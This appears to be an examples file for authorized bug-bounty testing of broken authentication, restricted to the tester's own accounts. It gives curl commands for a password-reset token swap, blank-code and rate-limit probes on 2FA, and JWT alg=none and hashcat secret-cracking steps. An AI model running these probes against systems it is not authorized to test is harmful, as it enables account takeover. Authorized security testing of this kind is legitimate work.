# broken-auth — Examples

Target `app.target.com` in scope; own test accounts only; policy allows limited probing (≤10 req/s on auth endpoints).

## Example 1 — Password-reset token analysis

```bash
D=target.com
OUT=outputs/vulns/$D

# request reset for your account
curl -s -X POST "https://app.$D/api/password/reset" -H 'Content-Type: application/json' \
  -d '{"email":"you@test.com"}' -w '\n%{http_code}\n'

# capture the token from your email; analyze: length, charset, expiry, single-use
# try: reuse after successful reset, reset token for account B (swap email param on confirm)
curl -s -w '\n%{http_code}\n' -X POST "https://app.$D/api/password/confirm" \
  -H 'Content-Type: application/json' \
  -d '{"email":"victim-test-account@test.com","token":"TOKEN_YOU_OWN","password":"NewPass1!"}'
```

## Example 2 — OTP/2FA probes (small samples only)

```bash
# blank / zero / reused code on your own 2FA verify
for code in '' '000000'; do
  curl -s -o /dev/null -w "code='$code' -> %{http_code}\n" -b 'session=you' \
    -X POST "https://app.$D/api/2fa/verify" -H 'Content-Type: application/json' \
    -d "{\"code\":\"$code\"}"
done
# rate-limit check: 15 rapid attempts, count 200s vs 429s
for i in $(seq 1 15); do
  curl -s -o /dev/null -w '%{http_code} ' -b 'session=you' -X POST "https://app.$D/api/2fa/verify" \
    -H 'Content-Type: application/json' -d '{"code":"123456"}'
done; echo
```

## Example 3 — JWT analysis

```bash
# decode your own token
echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .
# alg=none test (only if policy allows active auth attacks)
python3 -m jwt_tool "$TOKEN" none
# weak-secret crack (own token only): hashcat -m 16500 token.txt rockyou.txt --quiet
```

Log leads to `auth-leads.json` + `notes/session-<date>.md`.
